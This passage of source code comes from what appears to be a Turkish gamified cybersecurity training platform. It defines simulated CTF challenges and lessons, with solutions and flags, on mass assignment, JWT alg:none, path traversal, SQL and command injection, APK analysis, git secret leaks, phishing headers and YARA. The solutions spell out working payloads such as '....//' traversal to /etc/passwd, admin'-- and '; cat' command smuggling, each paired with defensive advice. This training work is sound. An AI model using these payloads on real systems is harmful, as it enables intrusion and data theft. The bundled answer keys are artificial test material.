<pre class="code">curl -X POST --json '{"user":"ajan","pass":"123"}' http://hedef.local/api/kayit
jwt <donen token>
curl -X POST --json '{"user":"ajan","pass":"123","isAdmin":true}' http://hedef.local/api/kayit
curl -H "Authorization: Bearer <admin token>" http://hedef.local/api/yonetim</pre>
<h4>Mantık zinciri</h4>
<p><b>1.</b> Kayıt JSON'u modele doğrudan yazılıyor → istemci isAdmin alanını belirleyebiliyor (Mass Assignment). <b>2.</b> Dönen JWT'de role:admin. <b>3.</b> /api/yonetim token payload'ına güveniyor, imza doğrulaması yok → admin içeriği. Alternatif yol: JWT panelinde alg:none + role:admin ile token üret — imzasız token da kabul edilir.</p>
<div class="co co-danger"><b>SAVUNMA</b>Kayıtta alan beyaz listesi (user/pass/email). JWT'de imza doğrulaması zorunlu, alg:none reddedilmeli, rol sunucu tarafında atanmalı.</div>
<h4>Gerçek hayatta</h4>
<p>GitHub'ın 2012 mass assignment olayı (Rails) bu açığın ünlü örneği. JWT alg:none, 2015'te kütüphaneleri kasıp kavurdu. Bounty'de ikisi de kritik seviye.</p>`,
      setup(E){
        const mk=(role)=>CRYPTO.jwtForge({alg:'HS256',typ:'JWT'},{user:'ajan',role});
        E.web('http://hedef.local/',{body:'<html><body><h1>SiberAPI</h1><p>Kayıt: POST /api/kayit · Yönetim: /api/yonetim</p></body></html>'});
        E.web('http://hedef.local/api/kayit',req=>{
          const admin=req.data.isAdmin===true||req.data.isAdmin==='true';
          return {status:201,body:JSON.stringify({ok:true,user:req.data.user||'ajan',token:mk(admin?'admin':'user')},null,1),headers:{'Content-Type':'application/json'}};
        });
        E.web('http://hedef.local/api/yonetim',req=>{
          const auth=req.headers['Authorization']||'';
          const tok=auth.replace(/^Bearer\s+/i,'');
          const d=CRYPTO.jwtDecode(tok);
          if(d&&d.payload.role==='admin') return {status:200,body:'YÖNETİM PANELİ\nHoş geldin admin.\nFlag: '+E.flag+'\n(Not: imza hiç doğrulanmadı — açık!)'};
          return {status:403,body:'403 — role:admin gerekli. Mevcut rol: '+(d?d.payload.role:'(token yok)')};
        });
        E.file('/beni_oku.txt','BOUNTY BRIFINGI\n1) POST /api/kayit — JSON govdesine dikkat\n2) Token cozumle: jwt <token>\n3) /api/yonetim — Authorization: Bearer\nJWT paneli Araclar\'da.');
      }},
    {id:'c10q3',title:'Path Traversal: Filtre Atlatma',diff:3,xp:250,flag:'SIBER{dizin_kacti}',
      story:'Dosya indirme endpoint\'i var: /indir?dosya=rapor.pdf. Geliştirici "../" dizilerini siliyor — kendini güvende sanıyor. Tek geçişli filtre, klasik bir hata.',
      objectives:['Normal indirmeyi gör','Traversal dene ve filtreyi gözlemle','Filtreyi atlatıp /etc/passwd oku'],
      hints:[
        'curl "http://hedef.local/indir?dosya=rapor.pdf" normal. ../../etc/passwd dene — filtre ne diyor?',
        'Filtre ../ dizilerini BİR KEZ siliyor. ....// yaz: içindeki ../ silinince geriye yine ../ kalır!',
        'curl "http://hedef.local/indir?dosya=....//....//etc/passwd" → passwd + flag. submit et.'
      ],
      solution:`
<h4>Adım adım</h4>
<pre class="code">curl "http://hedef.local/indir?dosya=rapor.pdf"
curl "http://hedef.local/indir?dosya=../../etc/passwd"
curl "http://hedef.local/indir?dosya=....//....//etc/passwd"
submit SIBER{dizin_kacti}</pre>
<h4>Filtre neden çöküyor?</h4>
<p><code>....//</code> = <code>..</code> + <code>../</code> + <code>/</code>. Filtre ortadaki <code>../</code>'yi silince <code>../</code> KALIR. Tek geçişli kara liste filtrelerinin tamamı bu mantıkla atlatılır. URL kodlama (%2e%2e%2f), çift kodlama, ters slash da benzer yollardır.</p>
<div class="co co-info"><b>SAVUNMA</b>Kara liste değil beyaz liste: izinli dosya adları sabit. Yol canonicalize edilmeli (resolve) ve kök dizin altında kaldığı DOĞRULANMALI. Filtreleme güvenlik değildir.</div>
<h4>Gerçek hayatta</h4>
<p>Path traversal, bounty'de sık ve etkilidir: /etc/passwd, uygulama konfigürasyonu, kaynak kod, bulut metadata (169.254.169.254). CVSS genelde yüksek.</p>`,
      setup(E){
        const passwd='root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:/var/www:/usr/sbin/nologin\najan:x:1000:1000:/home/ajan:/bin/sh\n# FLAG: '+E.flag;
        E.web('http://hedef.local/',{body:'<html><body><h1>Dosya Merkezi</h1><p>İndirme: /indir?dosya=rapor.pdf</p></body></html>'});
        E.web('http://hedef.local/indir',req=>{
          const raw=(req.query&&req.query.dosya)||'';
          if(raw==='rapor.pdf') return {status:200,body:'%PDF-1.4 (simülasyon)\nAYLIK RAPOR — genel içerik, sır yok.',headers:{'Content-Type':'application/pdf'}};
          const clean=raw.replace(/\.\.\//g,'');
          if(clean.includes('etc/passwd')) return {status:200,body:passwd,headers:{'Content-Type':'text/plain'}};
          if(raw.includes('../')) return {status:403,body:'403 — güvenlik filtresi "../" dizilerini engelledi.\n(İpucu: filtre tek geçişli. ....// dene.)'};
          return {status:404,body:'404 — dosya bulunamadı: '+clean};
        });
        E.file('/beni_oku.txt','BOUNTY BRIFINGI\nHedef: /indir?dosya=...\nFiltre: ../ dizileri siliniyor (tek gecis)\nHedef dosya: /etc/passwd');
      }},
    {id:'c10q4',title:'Enjeksiyon Üçlüsü',diff:3,xp:250,flag:'SIBER{enjeksiyon_ustasi}',
      story:'Giriş formu SQL sorgusuna girdiği doğrudan ekliyor. Yanında bir ping aracı ve bir yorum kutusu var. Üç enjeksiyon türünü de tanı — görsel panelde mantığı izle, terminalde SQLi ile flag\'i al.',
      objectives:['SQLi ile parola kontrolünü atlat','XSS ve Command Injection mantığını panelde izle','Flag\'i gönder'],
      hints:[
        'curl -X POST -d "user=admin&pass=x" http://hedef.local/giris → hatalı şifre. Sorgu: SELECT ... WHERE user=\'admin\' AND pass=\'x\'',
        'user=admin\'-- gönder: -- sorgunun kalanını yorum yapar, parola koşulu düşer. (Araçlar > Enjeksiyon paneli canlı gösterir)',
        'curl -X POST -d "user=admin\'--&pass=x" http://hedef.local/giris → flag. ping 127.0.0.1; cat /gizli/not.txt ile cmd injection\'ı da dene.'
      ],
      solution:`
<h4>Adım adım</h4>
<pre class="code">curl -X POST -d "user=admin&pass=yanlis" http://hedef.local/giris
curl -X POST -d "user=admin'--&pass=x" http://hedef.local/giris
ping 127.0.0.1; cat /gizli/not.txt
submit SIBER{enjeksiyon_ustasi}</pre>
<h4>Üç enjeksiyon, tek kök neden</h4>
<p><b>SQLi:</b> girdi SQL'e kaçışsız eklenir → <code>admin'--</code> parola koşulunu yorum yapar. <b>XSS:</b> girdi HTML'e kaçışsız basılır → <code>&lt;script&gt;</code> kurbanın tarayıcısında çalışır. <b>Command Injection:</b> girdi shell komutuna eklenir → <code>; cat /flag</code> ikinci komut olur. Kök neden aynı: <b>veri ile kodun karışması</b>.</p>
<div class="co co-info"><b>SAVUNMA</b>SQL: parametreli sorgu (prepared statement). XSS: çıktı kodlama + CSP. Cmd: shell'e girdi sokma, API kullan; kaçış/allowlist. Enjeksiyon panelinde üçünü de canlı izle.</div>
<h4>Gerçek hayatta</h4>
<p>SQLi hâlâ OWASP A03. sqlmap otomatikleştirir ama bounty'de manuel PoC daha değerlidir. XSS'te CSP bypass, cmd injection'da blind technique ileri konulardır.</p>`,
      setup(E){
        E.web('http://hedef.local/',{body:'<html><body><h1>Portal</h1><form action="/giris" method="POST"><input name="user"><input name="pass" type="password"></form></body></html>'});
        E.web('http://hedef.local/giris',req=>{
          const u=String(req.data.user||'');
          if(/admin'\s*(--|#)/.test(u)||/'\s*OR\s*'1'='1/i.test(u)) return {status:200,body:'Giriş başarılı (SQLi ile parola koşulu atlandı!)\nFlag: '+E.flag};
          if(u==='admin'&&req.data.pass==='siber2026') return {status:200,body:'Giriş başarılı. Hoş geldin admin. (Ama flag enjeksiyon yolunda...)'};
          return {status:401,body:'Hatalı kullanıcı/şifre.\nSorgu: SELECT * FROM users WHERE user=\''+u+'\' AND pass=\''+(req.data.pass||'')+'\' — girdi doğrudan ekleniyor!'};
        });
        E.file('/gizli/not.txt','GIZLI NOT\nCommand injection calisti: ping girdisi shell\'e ekleniyor.\nBu dosyayi ; cat ile okuyabildin.\nFlag SQLi yolunda: /giris');
        E.file('/beni_oku.txt','BOUNTY BRIFINGI\n/giris: SQLi adayi\nping: command injection adayi\nYorum kutusu: XSS (panelde)\nArac: Enjeksiyon paneli + curl');
      }}
  ]
});

/* ================= BÖLÜM 11: MOBİL & GIT ================= */
CHAPTERS.push({
  id:'c11',no:11,title:'Mobil & Git',sub:'APK analizi ve commit geçmişi',icon:'📱',color:'var(--violet)',
  brief:'Sırlar iki yerde unutulur: uygulamanın içinde ve geçmişte. APK\'yı kaynaklarına ayır, git geçmişini kaz. Silinen hiçbir şey gerçekten silinmez.',
  lessons:[
    {id:'c11l1',title:'APK Anatomisi',html:`
<h4>APK nedir?</h4>
<p>Android uygulaması = ZIP arşivi. İçinde: <code>AndroidManifest.xml</code> (bileşenler, izinler), <code>classes.dex</code> (derlenmiş kod), <code>res/</code> (kaynaklar: strings.xml!), <code>lib/</code>. İmza ile doğrulanır.</p>
<h4>İki araç</h4>
<pre class="code">apktool d app.apk    # kaynaklari cozer: Manifest + strings.xml + smali
jadx app.apk         # Java kaynaklarina decompile eder</pre>
<h4>Neye bakılır?</h4>
<ul>
<li><b>AndroidManifest.xml:</b> <code>android:exported="true"</code> activity/service — dışarıdan çağrılabilir bileşen. Yetki kontrolü yoksa backdoor.</li>
<li><b>res/values/strings.xml:</b> geliştiriciler API anahtarını buraya gömer! <code>grep -r api_key</code></li>
<li><b>Java/smali kodu:</b> hardcoded URL, parola, kripto anahtarı.</li>
<li><b>İzinler:</b> gereksiz CAMERA/LOCATION/CONTACTS istemi — kötüye kullanım sinyali.</li>
</ul>
<div class="co co-warn"><b>NE ARAMIYORUZ?</b>Dinamik analiz, Frida hook (ileri konu). Statik analiz önce gelir: strings.xml ve Manifest çoğu mobil bulguyu verir. Gerçek hayatta: MobSF otomatik tarar.</div>
<div class="co co-tip"><b>ETİK</b>Yalnızca kendi uygulaman veya izinli bounty kapsamındaki APK. Üçüncü taraf uygulamayı tersine mühendislik lisans/hukuk sorunu olabilir.</div>`},
    {id:'c11l2',title:'Git Geçmişi Hafızası',html:`
<h4>Git silmez, biriktirir</h4>
<p>Commit'ler değişmez nesnelerdir. "Anahtarı sildim" commit'i, anahtarı geçmişten SİLMEZ — sadece yeni sürümden kaldırır. Eski commit'te anahtar durur.</p>
<pre class="code">cd /repo
git log              # commit listesi (hash + mesaj)
git show e4f5a6b     # o commit'in tam diff'i
git diff a1b2c3d 9c8d7e6   # iki surum arasi fark</pre>
<h4>Diff okuma</h4>
<p><code>-</code> ile başlayan satır SİLİNEN, <code>+</code> ile başlayan EKLENEN. "API anahtarı kaldırıldı" commit'inde <code>-API_KEY=...</code> satırı — silinen değer, yani sırrın kendisi!</p>
<div class="co co-info"><b>MANTIK</b>Git bir zaman makinesidir. .git dizini yayındaysa (web kökünde) tüm geçmiş indirilebilir: GitTools/Dumper. Gerçek sızmaların büyük kısmı: public repo'ya yanlışlıkla commit'lenen anahtar.</div>
<h4>Gerçek hayatta</h4>
<p>trufflehog/gitleaks repo geçmişini anahtar için tarar. GitHub secret scanning. Anahtar sızdıysa: İPTAL ET (rotate) — commit silmek yetmez, geçmiş her klonda yaşar.</p>`}
  ],
  quiz:[
    {q:'APK\'da API anahtarı en çok nerede unutulur?',o:['classes.dex şifreli','res/values/strings.xml','AndroidManifest izinleri','lib/ altında'],a:1,w:'strings.xml kaynak dosyası düz metindir; grep -r api_key ile saniyede bulunur.'},
    {q:'exported="true" ne demek?',o:['Uygulama şifreli','Bileşen dış uygulamalardan çağrılabilir','APK imzasız','İzin yok'],a:1,w:'Exported activity/service başka uygulamaların intent göndermesine açıktır; yetki kontrolü yoksa backdoor.'},
    {q:'"Anahtarı kaldırdım" commit\'i geçmişi temizler mi?',o:['Evet','Hayır — eski commit\'te anahtar durur, git show ile görünür','Sadece main dalında','git log siler'],a:1,w:'Git nesneleri değişmezdir. Çözüm: anahtarı iptal etmek (rotate), geçmişi filtrelemek (BFG) yetmez.'}
  ],
  challenges:[
    {id:'c11q1',title:'APK Analizi',diff:2,xp:200,flag:'SIBER{apk_strings_sizintisi}',
      story:'Şüpheli bir APK ele geçti: VaultApp. Kaynak kodu yok ama APK bir ZIP — kaynaklarına ayrılabilir. Manifest\'te dışarı açık bir kapı, strings.xml\'de unutulmuş bir anahtar var.',
      objectives:['APK\'yı kaynaklarına ayır','Exported bileşeni ve gömülü anahtarı bul','Flag\'i gönder'],
      hints:[
        'apktool d app.apk → app_cikti/ klasörü oluşur (Dosya Ağacı\'nda gör). jadx app.apk Java kaynaklarını verir.',
        'grep -r "exported" /app_cikti → AdminPanel exported=true. grep -r "api_key" /app_cikti → strings.xml.',
        'strings.xml içindeki api_key değeri flag biçiminde. submit et.'
      ],
      solution:`
<h4>Adım adım</h4>
<pre class="code">file app.apk
apktool d app.apk
cat /app_cikti/AndroidManifest.xml
grep -r api_key /app_cikti
cat /app_cikti/res/values/strings.xml
jadx app.apk
grep -r BASE_URL /jadx_cikti</pre>
<h4>Mantık</h4>
<p>APK = ZIP. apktool kaynakları çözer: Manifest bileşen haritasıdır — <code>exported="true"</code> AdminPanel, dışarıdan intent ile çağrılabilir bir backdoor adayı. strings.xml düz metin kaynaklarıdır: geliştirici API anahtarını oraya gömmüş. jadx Java'ya çevirir: hardcoded URL/anahtar kodda da doğrulanır.</p>
<div class="co co-info"><b>SAVUNMA</b>Sırları APK'ya gömme (sunucu tarafı + short-lived token). exported=false veya permission koruması. ProGuard/R8 obfuscation güvenlik DEĞİLDİR, sadece yavaşlatır.</div>
<h4>Gerçek hayatta</h4>
<p>MobSF (otomatik statik analiz), jadx-gui, apktool. Mobil bounty'de ilk 10 dakika: Manifest + strings + hardcoded URL taraması.</p>`,
      setup(E){
        const manifest='<?xml version="1.0" encoding="utf-8"?>\n<manifest package="com.siber.vault">\n  <uses-permission android:name="android.permission.INTERNET"/>\n  <application android:label="VaultApp">\n    <activity android:name=".MainActivity" android:exported="true">\n      <intent-filter><action android:name="android.intent.action.MAIN"/></intent-filter>\n    </activity>\n    <!-- DIKKAT: asagidaki panel disariya acik ve yetki kontrolu YOK -->\n    <activity android:name=".AdminPanel" android:exported="true"/>\n    <service android:name=".SyncService" android:exported="false"/>\n  </application>\n</manifest>';
        const strings='<resources>\n  <string name="app_name">VaultApp</string>\n  <string name="api_base">https://api.siber-vault.local</string>\n  <!-- TODO: anahtari sunucuya tasi, burada durmasin! -->\n  <string name="api_key">'+E.flag+'</string>\n  <string name="welcome">Kasa uygulamasina hos geldiniz</string>\n</resources>';
        E.file('/app.apk','PK\x03\x04....apk (zip) govdesi....classes.dex....',{magic:'zip',apk:{
          dir:'app_cikti',manifest,strings,
          smali:'.class public Lcom/siber/vault/AdminPanel;\n.super Landroid/app/Activity;\n# exported=true — dis intent ile cagrilabilir\n.method protected onCreate\n  # yetki kontrolu YOK\n.end method',
          java:{'com/siber/vault/ApiClient.java':'package com.siber.vault;\npublic class ApiClient {\n  // hardcoded — kotu pratik!\n  static final String BASE_URL = "https://api.siber-vault.local";\n  static final String API_KEY = "'+E.flag+'";\n}'}}});
        E.file('/beni_oku.txt','MOBIL BRIFING\nSupheli APK: app.apk\nArac: apktool d app.apk / jadx app.apk\nAranan: exported bilesen + gomulu anahtar');
      }},
    {id:'c11q2',title:'Git Geçmişi Sızıntısı',diff:2,xp:200,flag:'SIBER{git_gecmisi_unutmaz}',
      story:'Bir repo ele geçti. Son sürümde sır yok — "anahtar kaldırıldı" commit\'i atılmış. Ama git bir zaman makinesidir: silinen satır, silindiği commit\'te yaşamaya devam eder.',
      objectives:['Commit geçmişini listele','Anahtarın silindiği commit\'i bul','Eski sürümden flag\'i çıkar'],
      hints:[
        'cd /repo && git log → üç commit. "anahtar kaldirildi" mesajlı olan şüpheli.',
        'git show <hash> → diff: - ile başlayan satır SİLİNEN değerdir. Silinen API_KEY satırına bak.',
        'git diff <ilk> <son> de gösterir. Bulunan SIBER{...} değerini submit et.'
      ],
      solution:`
<h4>Adım adım</h4>
<pre class="code">cd /repo
git log
git show 9c8d7e6
git diff a1b2c3d 9c8d7e6
submit SIBER{git_gecmisi_unutmaz}</pre>
<h4>Mantık</h4>
<p>Commit'ler değişmez nesnelerdir; "silme" sadece yeni ağaçta dosyayı değiştirir. <code>git show</code> ilgili commit'in diff'ini gösterir: <code>-API_KEY=SIBER{...}</code> satırı, kaldırılan sırrın kendisidir. .git dizini ele geçtiyse tüm geçmiş ele geçer.</p>
<div class="co co-warn"><b>SAVUNMA</b>Anahtar sızdıysa İPTAL ET (rotate). Geçmiş temizliği (BFG/filter-repo) ancak rotate ile birlikte anlam taşır; her klon geçmişin kopyasıdır.</div>
<h4>Gerçek hayatta</h4>
<p>gitleaks/trufflehog, GitHub secret scanning, GitTools (yayındaki .git dizini). "Public repo'ya anahtar commit'lemek" en yaygın gerçek sızıntı türüdür.</p>`,
      setup(E){
        const flag=E.flag;
        E.file('/repo/README.md','VaultApp konfigurasyon deposu.\nGuncel surumde sir bulunmaz — temizlik yapildi.');
        E.file('/repo/config.env','API_BASE=https://api.siber-vault.local\nAPI_KEY=ENVIRONMENT_VARIABLE\n# anahtar artik ortam degiskeninden okunuyor');
        E.file('/repo/.git/HEAD','ref: refs/heads/main');
        E.set('git',{path:'/repo',commits:[
          {hash:'a1b2c3d',author:'dev <dev@siber.local>',date:'2026-10-02 10:14',msg:'ilk commit: konfigurasyon',diff:'diff --git a/config.env b/config.env\nnew file mode 100644\n--- /dev/null\n+++ b/config.env\n@@ -0,0 +1,2 @@\n+API_BASE=https://api.siber-vault.local\n+DEBUG=true'},
          {hash:'e4f5a6b',author:'dev <dev@siber.local>',date:'2026-10-05 16:40',msg:'API anahtari eklendi',diff:'diff --git a/config.env b/config.env\n--- a/config.env\n+++ b/config.env\n@@ -1,2 +1,3 @@\n API_BASE=https://api.siber-vault.local\n DEBUG=true\n+API_KEY='+flag},
          {hash:'9c8d7e6',author:'guvenlik <sec@siber.local>',date:'2026-11-20 09:02',msg:'anahtar kaldirildi (guvenlik)',diff:'diff --git a/config.env b/config.env\n--- a/config.env\n+++ b/config.env\n@@ -1,3 +1,3 @@\n API_BASE=https://api.siber-vault.local\n DEBUG=true\n-API_KEY='+flag+'\n+API_KEY=ENVIRONMENT_VARIABLE'}
        ]});
      }}
  ]
});

/* ================= BÖLÜM 12: BLUE TEAM ================= */
CHAPTERS.push({
  id:'c12',no:12,title:'Mavi Takım',sub:'Oltalama, YARA, kod denetimi',icon:'🛡️',color:'var(--blue)',
  brief:'Saldırmayı biliyorsun — şimdi savunma sanatı. Mavi Takım düşünmesi: kanıtı oku, göstergeyi bul, kuralı yaz, açığı kapat. Her kırmızı görevin bir mavi karşılığı vardır.',
  lessons:[
    {id:'c12l1',title:'SOC & Oltalama Analizi',html:`
<h4>SOC analisti ne yapar?</h4>
<p>Güvenlik Operasyon Merkezi: izle → tespit et → analiz et → müdahale et. Temel beceri: <b>kanıt okuma</b> — e-posta başlığı, log, paket, dosya.</p>
<h4>E-posta başlığı anatomisi</h4>
<pre class="code">From: "BT Destek" <destek@siberbank-guvenlik.com>
Return-Path: <bounce@spam-host.example>
Received-SPF: fail (gonderen IP yetkili degil)
Authentication-Results: dkim=fail; spf=fail
Received: from unknown (185.220.x.x)</pre>
<ul>
<li><b>SPF:</b> gönderen IP, alan adının yetkili sunucusu mu? <code>fail</code> = taklit sinyali.</li>
<li><b>DKIM:</b> mesaj imzası doğrulanıyor mu? <code>fail</code> = içerik/gönderen sahte olabilir.</li>
<li><b>Return-Path ≠ From:</b> zarf ile görünen gönderen farklı — klasik oltalama.</li>
<li><b>Görünen link ≠ gerçek link:</b> "bankaniz.com" yazan linkin href'i başka alan adı olabilir.</li>
</ul>
<div class="co co-tip"><b>MANTIK</b>Tek gösterge yanıltabilir; ZİNCİR kur: SPF fail + DKIM fail + alakasız alan adı + aciliyet dili ("hemen tıklayın") = yüksek güvenle oltalama. Kanıtı raporla, IOC çıkar (alan adı, IP, hash).</div>
<h4>MITRE ATT&CK</h4>
<p>Saldırgan davranışlarının ortak dili: T1566 Phishing, T1059 Command Execution, T1068 Exploitation for PrivEsc... Her bulguyu bir tekniğe eşle — raporun profesyonelleşir, savunman sistematikleşir. Harita: Hub > ATT&CK.</p>`},
    {id:'c12l2',title:'YARA ve Kod Denetimi',html:`
<h4>YARA: dosya avcısı kural dili</h4>
<p>YARA, dosyaları <b>içerik desenleriyle</b> sınıflandırır. Zararlı ailelerini imza/metin dizileriyle yakalarsın:</p>
<pre class="code">rule SiberRAT {
  strings:
    $a = "SiberRAT"
    $b = "cmd_exec"
  condition:
    $a and $b
}</pre>
<p><b>strings:</b> aranacak metin/hex desenler. <b>condition:</b> mantık ($a and $b, any of them, all of them, 2 of them). Bu akademideki YARA editörü 5 örnek dosya üzerinde kuralını canlı test eder.</p>
<div class="co co-warn"><b>YANLIŞ POZİTİF</b>Tek yaygın dize ("siber") temiz dosyaları da yakalar. İyi kural: zararlıya ÖZGÜ desen kombinasyonu. Test seti şart: 2 zararlı + 3 temiz.</div>
<h4>Kod içi açık avı (Code Audit)</h4>
<p>Kaynak kodda klasik kırmızı bayraklar:</p>
<ul>
<li><b>Hardcoded sır:</b> PASSWORD = "..." , API_KEY = "..."</li>
<li><b>SQL birleştirme:</b> "SELECT ... WHERE user='" + input + "'"</li>
<li><b>eval/exec:</b> kullanıcı girdisi kod olarak çalıştırılıyor</li>
<li><b>Debug endpoint:</b> /debug, test=True, DEBUG=True yayında</li>
<li><b>Güvensiz deserialize:</b> pickle.loads(girdi)</li>
</ul>
<p>Bu görevde kaynak satırlarına dokunarak açıklı satırları işaretlersin — gerçek audit'in oyunlaştırılmış hali. grep de iş görür: <code>grep -n "eval\\|PASSWORD\\|SELECT" kaynak/auth.py</code></p>`}
  ],
  quiz:[
    {q:'SPF fail + DKIM fail + From≠Return-Path. Sonuç?',o:['Normal e-posta','Yüksek olasılıkla oltalama/taklit','Sunucu hatası','Şifreli e-posta'],a:1,w:'Üç bağımsız gösterge aynı yönde: gönderen taklit ediliyor. Zincir kurarak karar ver.'},
    {q:'İyi YARA kuralı hangisi?',o:['Tek yaygın kelime','Zararlıya özgü desen kombinasyonu + test seti','Dosya adı','Boyut > 1MB'],a:1,w:'Özgünlük + kombinasyon yanlış pozitifi düşürür; temiz/zararlı test setiyle doğrulanır.'},
    {q:'"SELECT ... WHERE user=\'"+input+"\'" satırı ne riski taşır?',o:['XSS','SQL Injection','CSRF','Traversal'],a:1,w:'Girdi sorguya birleştiriliyor → SQLi. Çözüm: parametreli sorgu.'}
  ],
  challenges:[
    {id:'c12q1',title:'Oltalama: Başlık Analizi',diff:2,xp:200,flag:'SIBER{spf_dkim_fail}',
      story:'SOC kuyruğuna şüpheli bir e-posta düştü: "Bankanız hesabınızı kapatıyor — hemen tıklayın." Başlıkları oku, taklit zincirini kur. Görsel panel kanıtları renklendirir.',
      objectives:['E-posta başlıklarını incele','SPF/DKIM durumunu ve gönderen tutarsızlığını bul','Operasyon notundaki flag\'i gönder'],
      hints:[
        'cat /eposta.eml (veya 📧 E-posta paneli). Received-SPF ve Authentication-Results satırlarına bak.',
        'SPF=fail, DKIM=fail, Return-Path farklı alan adı, link görünen≠gerçek. Taklit zinciri tamam.',
        'Başlıkların sonundaki X-SOC-Not satırında flag var. submit et.'
      ],
      solution:`
<h4>Adım adım</h4>
<pre class="code">cat /eposta.eml
grep -i "spf\\|dkim\\|return-path" /eposta.eml
submit SIBER{spf_dkim_fail}</pre>
<h4>Kanıt zinciri</h4>
<p><b>1.</b> Görünen gönderen "siberbank.destek" ama alan adı siberbank-guvenlik.com (taklit alan adı). <b>2.</b> Received-SPF: fail — gönderen IP yetkisiz. <b>3.</b> DKIM: fail — imza doğrulanmıyor. <b>4.</b> Return-Path alakasız spam host. <b>5.</b> Link metni banka, href farklı alan adı. <b>6.</b> Aciliyet dili. Altı gösterge, tek karar: oltalama.</p>
<div class="co co-info"><b>SAVUNMA</b>SPF/DKIM/DMARC politikaları (p=reject), e-posta gateway filtreleri, kullanıcı eğitimi, link rewrite. IOC'ları (alan adı/IP) blok listesine ekle.</div>
<h4>Gerçek hayatta</h4>
<p>SOC'de ilk 5 dakika: başlık analizi + URL itibarı (VirusTotal, URLhaus). MITRE T1566.001/.002. Rapor: kanıt zinciri + IOC + etki + öneri.</p>`,
      setup(E){
        const eml='From: "SiberBank BT Destek" <destek@siberbank-guvenlik.com>\nTo: ajan@siber.local\nSubject: HESABINIZ KAPATILIYOR — hemen dogrulayin!\nDate: Tue, 15 Dec 2026 09:12:44 +0300\nReturn-Path: <bounce@spam-host.example>\nReceived: from unknown (185.220.101.7) by mail.siber.local\nReceived-SPF: fail (siber.local: domain of siberbank-guvenlik.com does not designate 185.220.101.7 as permitted sender)\nAuthentication-Results: mail.siber.local; spf=fail; dkim=fail (imza dogrulanamadi); dmarc=fail\nMessage-ID: <9f3k2@spam-host.example>\nMIME-Version: 1.0\nContent-Type: text/html\n\n<html><body>\n<p>Sayin musterimiz, hesabiniz 24 saat icinde KAPATILACAKTIR.</p>\n<p>Hemen dogrulayin: <a href="http://siberbank-guvenlik.com.giris-tr.example/dogrula">https://siberbank.com/dogrula</a></p>\n<p>— SiberBank Guvenlik Ekibi</p>\n</body></html>\n<!-- X-SOC-Not: operasyon flag='+E.flag+' -->';
        E.file('/eposta.eml',eml);
        E.set('email',{file:'/eposta.eml',indicators:[
          {k:'spf',label:'SPF: fail',why:'Gönderen IP (185.220.101.7), alan adının yetkili sunucusu değil.'},
          {k:'dkim',label:'DKIM: fail',why:'Mesaj imzası doğrulanamadı — içerik/gönderen sahte olabilir.'},
          {k:'returnpath',label:'Return-Path ≠ From',why:'Zarf göndericisi (spam-host.example) görünen gönderenden farklı.'},
          {k:'domain',label:'Taklit alan adı',why:'siberbank-guvenlik.com ≠ siberbank.com. Benzer ad, farklı sahiplik.'},
          {k:'link',label:'Link metni ≠ href',why:'Görünen siberbank.com, gerçek hedef giris-tr.example.'},
          {k:'urgency',label:'Aciliyet dili',why:'"24 saat içinde kapatılacak" — panik yaratıp tıklama oranını artırma taktiği.'}
        ]});
      }},
    {id:'c12q2',title:'YARA Kuralı Yaz',diff:3,xp:250,flag:'SIBER{yara_avcisi}',
      story:'5 örnek dosya karantinada: ikisi zararlı, üçü temiz. Görevin: zararlıları yakalayan, temizlere dokunmayan bir YARA kuralı yazmak. Editör kuralını canlı test eder.',
      objectives:['Örnek dosyaları incele','Özgün desenleri bul','Kuralı yaz, 5 örnekte test et, flag\'i al'],
      hints:[
        'strings /ornekler/ornek_1.dat ... — zararlılarda ortak iki dize var: SiberRAT ve cmd_exec. Temizlerde "siber" geçse de bu kombinasyon yok.',
        '🧬 YARA paneli: rule ... strings: $a="SiberRAT" $b="cmd_exec" condition: $a and $b. Test Et.',
        'Kural 2 zararlıyı yakalayıp 3 temizı ıskalarsa flag /yara_flag.txt dosyasına yazılır. cat ile oku.'
      ],
      solution:`
<h4>Adım adım</h4>
<pre class="code">ls /ornekler
strings /ornekler/ornek_1.dat
strings /ornekler/ornek_2.dat
strings /ornekler/ornek_3.dat
# YARA panelinde kural:
rule SiberRAT {
  strings:
    $a = "SiberRAT"
    $b = "cmd_exec"
  condition:
    $a and $b
}
# Test Et → 2/2 zararlı, 0/3 temiz → flag
cat /yara_flag.txt</pre>
<h4>Mantık</h4>
<p>İmza tabanlı tespit: zararlı ailesine <b>özgü</b> desen kombinasyonu. Tek başına "siber" dizesi temiz dosyaları da yakalar (yanlış pozitif). Kombinasyon (and) özgüllüğü artırır. Gerçek YARA'da hex desen, wildcard, dosya boyutu koşulları da vardır.</p>
<div class="co co-warn"><b>YANLIŞ POZİTİF TUZAĞI</b>"any of them" + tek yaygın dize = temiz dosya alarmı. Kural yazarken test seti olmadan asla yayına alma.</div>
<h4>Gerçek hayatta</h4>
<p>YARA, SOC/EDR/VT'nin ortak dili. Awesome-YARA kuralları, VirusTotal retrohunt. Zararlı analizinde aile imzası çıkarmak bu görevin profesyonel halidir.</p>`,
      setup(E){
        const samples=[
          {p:'/ornekler/ornek_1.dat',d:'MZ....binary....\nSiberRAT config v2.1\nc2=185.220.101.7:8443\ncmd_exec pipeline ready\nmutex=Global\\SiberRAT',mal:true},
          {p:'/ornekler/ornek_2.dat',d:'#!/bin/sh\n# siber-tools yedek betigi\nrsync -a /veri /yedek\necho "temiz betik"',mal:false},
          {p:'/ornekler/ornek_3.dat',d:'MZ....binary....\nloader stub\nSiberRAT dropper\ncmd_exec via CreateProcess\nsleep 60',mal:true},
          {p:'/ornekler/ornek_4.dat',d:'PDF belgesi\nsiber guvenlik raporu 2026\nicindekiler: risk analizi\n(temiz dokuman)',mal:false},
          {p:'/ornekler/ornek_5.dat',d:'ELF....binary....\nsiber_monitor agent\nmetric toplama: cpu, ram\n(temiz izleme ajani)',mal:false}
        ];
        samples.forEach(s=>E.file(s.p,s.d,{sample:s.mal}));
        E.set('yara',{samples:samples.map(s=>s.p),mal:samples.filter(s=>s.mal).map(s=>s.p),flag:E.flag});
        E.file('/beni_oku.txt','BLUE TEAM BRIFINGI\n5 ornek: /ornekler (2 zararli, 3 temiz)\nArac: strings + 🧬 YARA paneli\nHedef: zararliyi yakala, temizi birak');
      }},
    {id:'c12q3',title:'Kod İçi Açık Avı',diff:3,xp:250,flag:'SIBER{kod_denetimi}',
      story:'Yayına çıkmadan önce bir kod denetimi: auth.py. Dört kırmızı bayrak gömülü — hardcoded parola, SQL birleştirme, eval, debug endpoint. Satırları işaretle (🔍 Audit paneli) veya grep ile avla.',
